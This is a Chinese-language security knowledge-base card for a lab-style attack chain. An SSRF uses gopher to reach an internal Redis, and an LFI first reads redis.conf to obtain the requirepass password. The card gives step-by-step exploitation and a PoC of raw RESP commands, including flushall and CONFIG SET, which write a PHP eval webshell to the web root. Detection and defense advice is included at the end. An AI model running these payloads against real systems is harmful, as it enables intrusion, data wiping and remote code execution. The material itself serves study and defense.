---
id: web-generic-ssrf-redis-lfi-requirepass-gopher-auth-write-shell
title: SSRF + 内网 LFI 读 redis.conf 取 requirepass，再经 gopher AUTH pipeline 写 webshell
type: scenario
domain: web
path: web/generic/ssrf
technique: ssrf-lfi-redis-requirepass-gopher-auth-webshell
tags:
- ssrf
- lfi
- redis
- gopher
- requirepass
- auth
- webshell
- pipeline
- multi-service
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V913
  verified_at: '2026-11-17T16:51:14+08:00'
  notes: 已对照9053原文与关键图核对：img44 .28 的 LFI include($_GET['file'])、img47 ?file=/etc/redis.conf 读到 requirepass P@ssw0rd、img49 socat 抓 AUTH/flushall 原始 RESP、img50 Burp 整段两次 URL 编码、img51 gopher://172.72.23.28:6379/_ 重放、img52 shell.php?1=phpinfo() 成功(值含 RDB 头仍被 PHP 解析)，链路一致。修正：原文 LFI 与 Redis 同在 172.72.23.28（80 端口 LFI + 6379 Redis），卡片「另一台 Web/跨主机」改为同主机；PoC 中 SET 值按原文 set x "\n<?php eval(...)?>\n" 为 25 字节(首尾各 1 LF)，原写法字节数不符已改并加注释。dedup：与 web-generic-ssrf-redis-inline-protocol-crlf（AUTH pipeline 通用原理）及 dict 单命令卡非同一场景，本卡多了 LFI 取口令+同连接 AUTH 后写 shell 的完整跨服务链，--force 保留成立；dup-scan 无 pair。cve 空，原文未给版本。未复现。
url: /docs/web/generic/ssrf/web-generic-ssrf-redis-lfi-requirepass-gopher-auth-write-shell/
draft: false
kb_aliases:
- SSRF 打有密码 Redis
- LFI 读 redis.conf
- requirepass 泄露
- gopher AUTH pipeline
- dict 不能认证 Redis
- socat 抓 Redis 流量
---

## 一句话结论

内网 Redis 开启 `requirepass` 且 `dict://` 只能发单条命令无法先 AUTH 时，先借助同主机 80 端口 Web 的 LFI 读取 `/etc/redis.conf` 拿到口令，再用 `socat`/`redis-cli` 抓取一次真实认证与写文件会话的原始 RESP 字节，转换为 CRLF 并两次 URL 编码后经 SSRF gopher 重放，即可完成 AUTH + CONFIG SET + SET + SAVE 写入 webshell。

## 原理

- `dict://host:6379/<cmd>` 每个 URL 只携带一条命令且不能包含换行，无法在认证后的同一连接里执行后续命令；对 `requirepass` 保护的 Redis，dict 只能发出 `AUTH`，无法完成利用。
- gopher 能发送任意字节流，Redis 支持 pipeline：一次 TCP 连接内连续发送 `AUTH` 与后续命令，服务端逐条执行。把 RESP 数组按 `\r\n` 分隔写入 gopher data 即可。
- 口令来源：Redis 配置文件常见路径 `/etc/redis.conf`、`/etc/redis/redis.conf`、`/usr/local/redis/etc/redis.conf`；同主机 80 端口（或同内网其他主机）的 Web 若存在 LFI（如 `include($_GET['file'])`），可直接读取并搜索 `requirepass`。
- 构造方法：用 `socat -v tcp-listen:4444,fork tcp-connect:127.0.0.1:6379` 在本地转发，`redis-cli -h 127.0.0.1 -p 4444` 依次执行 AUTH、flushall、CONFIG SET dir/dbfilename、SET、SAVE，记录原始流量；把抓到的 `\r` 整理为 CRLF，再整体 URL 编码两次。
- 写入 webshell 依赖 Redis 进程对 Web 根目录有写权限且未禁用 CONFIG/SAVE；RDB 文件的二进制头会混入 PHP 文件，但 `<?php ... ?>` 片段仍会被 PHP 解析执行。

## 触发条件

- SSRF 入口可控 URL 且支持 gopher（能发送原始 TCP）；
- 内网 Redis 开启 requirepass，但可被 SSRF 主机访问；
- 同主机 80 端口（或同内网其他主机）存在可读任意文件的 LFI，能读到 Redis 配置文件；
- Redis 以可写 Web 目录的用户运行，CONFIG/SAVE 未被 rename/禁用。

## 利用步骤

1. 用 dict 探测 Redis：`dict://<redis_ip>:6379/info`，确认需要认证（NOAUTH）。
2. 枚举内网 Web 的 LFI，读取 `?file=/etc/redis.conf`，定位 `requirepass <password>`。
3. 本地起 socat 转发并用 redis-cli 走一遍认证与写 shell 命令，记录原始 RESP 流量。
4. 将原始流量中的 `\r` 统一为 `\r\n`，在 Burp 中对整段数据两次 URL 编码，拼到 `gopher://<redis_ip>:6379/_` 后。
5. 经 SSRF 发送；响应中出现 `+OK` 等即成功；访问 `http://<web_host>/shell.php?1=phpinfo();` 验证。

## PoC

```text
# LFI 读配置
http://172.72.23.28/?file=/etc/redis.conf   → requirepass P@ssw0rd

# 原始 RESP（示意，实际用 socat 抓取；SET 值为 "\n<?php eval($_GET[1]);?>\n"，首尾各 1 个 LF，共 25 字节）
*2\r\n$4\r\nauth\r\n$8\r\nP@ssw0rd\r\n
*1\r\n$8\r\nflushall\r\n
*4\r\n$6\r\nconfig\r\n$3\r\nset\r\n$3\r\ndir\r\n$13\r\n/var/www/html\r\n
*4\r\n$6\r\nconfig\r\n$3\r\nset\r\n$10\r\ndbfilename\r\n$9\r\nshell.php\r\n
*3\r\n$3\r\nset\r\n$1\r\nx\r\n$25\r\n\n<?php eval($_GET[1]);?>\n\r\n
*1\r\n$4\r\nsave\r\n

# 两次 URL 编码后
url=gopher://172.72.23.28:6379/_%25%32%61%25%33%32...
```

## 变体与关联

- 无密码 Redis：可跳过 AUTH，用 dict 逐条命令或 gopher 一次发送。
- 口令复用：Redis 密码可能与 SSH/MySQL/后台口令相同，可横向。
- 与 SSRF Redis inline/CRLF 卡（AUTH pipeline 通用原理）、Redis 写 webshell/cron/authorized_keys 卡关联。

## 检测与防御

- 检测：SSRF 请求中包含 gopher 到 6379；Redis 日志出现非常规 Web 来源的 AUTH+CONFIG SET；Web 目录出现带 RDB 头或 PHP 内容的文件；LFI 读取 redis.conf。
- 防御：Redis 绑定内网/回环并启用 ACL；配置文件名与目录最小权限；Web 禁用 LFI（白名单包含）；SSRF 出口禁 gopher/dict；Redis 以低权限用户运行且不可写 Web 目录。
